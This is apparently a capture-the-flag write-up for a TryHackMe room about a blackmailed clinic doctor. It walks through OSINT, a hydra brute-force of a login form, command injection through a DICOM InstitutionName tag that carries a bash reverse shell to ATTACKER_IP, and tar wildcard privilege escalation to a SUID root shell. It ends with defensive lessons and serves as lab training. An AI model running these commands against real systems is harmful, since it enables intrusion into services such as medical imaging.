# SQ3: Doctors Orders — Write-up

> TryHackMe room: [SQ3: Doctors Orders](https://tryhackme.com/room/sq3-doctors-orders-4dtbmvsp)
> Difficulty: Medium · Category: OSINT / Web / Privilege Escalation

## Overview

Sheriff Hashley suspects Dr. Will of the Cypher Creek Clinic is being coerced by an attacker. The room unfolds in four phases: **OSINT** to unmask the attacker, **credential cracking** against a social-network login, exploiting a **DICOM** imaging service for initial access, and **privilege escalation** via a vulnerable backup cron job.

## Phase 1 — OSINT

The in-universe "Cypher Creek Cyberspace" portal hosts several retro sites: a phpBB-style forum (**Town Cryer**), a Facebook-clone (**PeakBook**), a Strava-clone (**Trekkie**), a news site (**Gazette**), and a guestbook/library.

Cross-referencing handles across Town Cryer threads and Trekkie activity logs points to one user: `RidgeRunner_84`. Their Trekkie bio reads:

> "Always one step ahead. Know every path round the ridge — and every window in the valley."

Combined with a string of odd night-time "activities" that look more like surveillance routes than exercise, this handle is our suspect.

## Phase 2 — Credential Access

`RidgeRunner_84`'s public forum posts give away vocabulary that hints at a personal password. Harvesting that text with `cewl` builds a candidate wordlist, which I mangled with common patterns (capitalization, year suffixes, symbols like `!`, `1`, `123`).

I then brute-forced the PeakBook login form with `hydra`:

```bash
hydra -l RidgeRunner_84 -P wordlist.txt -t 16 -W 0 <TARGET_IP> -s 8080 http-post-form \
  "/peakbook/:login=^USER^&password=^PASS^:Incorrect email/username or password" -f
```

> **Gotcha:** POST to `/peakbook/` with the trailing slash — without it the server returns a 308 redirect that most tools (and hydra) won't follow, so every attempt silently fails.
>
> **Gotcha:** the handle used on the forum/Trekkie *is* the login username. A real name only appears after logging in — don't waste cycles brute-forcing a guessed real name as the username.

This recovers a valid PeakBook password for `RidgeRunner_84`.

## Phase 3 — Reading the Attacker's Messages

Logging into PeakBook reveals the account belongs to **"Ben Dit."** His inbox holds a blackmail conversation with **Dr Will Wellby**: Ben Dit is extorting the doctor into keeping the clinic's imaging system reachable, threatening to leak patient records otherwise.

In the thread, Ben Dit instructs the doctor to photograph the X-ray console's **Configuration → DICOM → Destinations** screen. That screenshot is attached to the message — downloading it and running OCR (`tesseract`) reveals:

| Field | Value |
|---|---|
| Local / Calling AE Title | `HAYWRD_XR1` |
| Destination / Called AE Title (County PACS — Orthanc) | `REDACTED` |
| DICOM port | `11112` |

## Phase 4 — Initial Access via DICOM

First, confirm connectivity with a C-ECHO:

```bash
echoscu -aet HAYWRD_XR1 -aec <CALLED_AE_TITLE> <TARGET_IP> 11112 -v
```

A successful `Association Accepted` / `Echo Response (Success)` confirms the AE titles and that the Orthanc-backed receiver is reachable.

The receiver runs an `--exec-on-reception`-style hook that passes DICOM metadata tags unsanitized into a shell command — the `InstitutionName` tag is the injection point. Using `pydicom`, build a minimal Secondary Capture object with a malicious tag:

```python
ds.InstitutionName = "x;bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1';"
```

Start a listener, then send the crafted file:

```bash
nc -lvnp 4444
storescu -aec <CALLED_AE_TITLE> -aet HAYWRD_XR1 <TARGET_IP> 11112 inj.dcm -v
```

This returns a reverse shell as the **`orthanc`** service user. The user flag sits at `/var/lib/orthanc/user.txt`.

## Phase 5 — Privilege Escalation

As `orthanc`, enumeration turns up a root cron job:

```
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh
```

which runs:

```bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```

The `archive` directory is writable by `orthanc`, and `tar`'s glob expansion is vulnerable to the classic **wildcard / checkpoint-action injection** (see [GTFOBins — tar](https://gtfobins.github.io/gtfobins/tar/)). Specially-named files make `tar` treat them as its own flags:

1. Write a payload script in the archive directory that copies `/bin/bash` and sets the SUID bit.
2. Create two decoy files named `--checkpoint=1` and `--checkpoint-action=exec=sh exploit.sh`.
3. Wait for the next cron tick (≤5 minutes) — `tar` runs as root, parses the filenames as flags, and executes the payload.
4. Run the resulting SUID bash with `-p` to get a root shell.

```bash
cd /var/lib/orthanc/archive
echo '#!/bin/sh
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash' > exploit.sh
chmod +x exploit.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh exploit.sh"

# wait for cron, then:
/tmp/rootbash -p
cat /root/root.txt
```

## Flags

| Flag | Value |
|---|---|
| AE title | `REDACTED` |
| user.txt | `THM{redacted}` |
| root.txt | `THM{redacted}` |

*Flags redacted per TryHackMe write-up guidelines — run the steps above to get your own.*

## Lessons

- Never trust unsanitized metadata (DICOM tags, EXIF, filenames, etc.) passed into a shell command.
- Never run `tar` / `zip` / `chown` with an unanchored glob (`*`) in an attacker-writable directory as root — use `--` and explicit paths, or `find … -exec`.
- Reusing a forum/fitness-app handle as a login username made the OSINT-to-credential pivot trivial — a reminder for real users too.
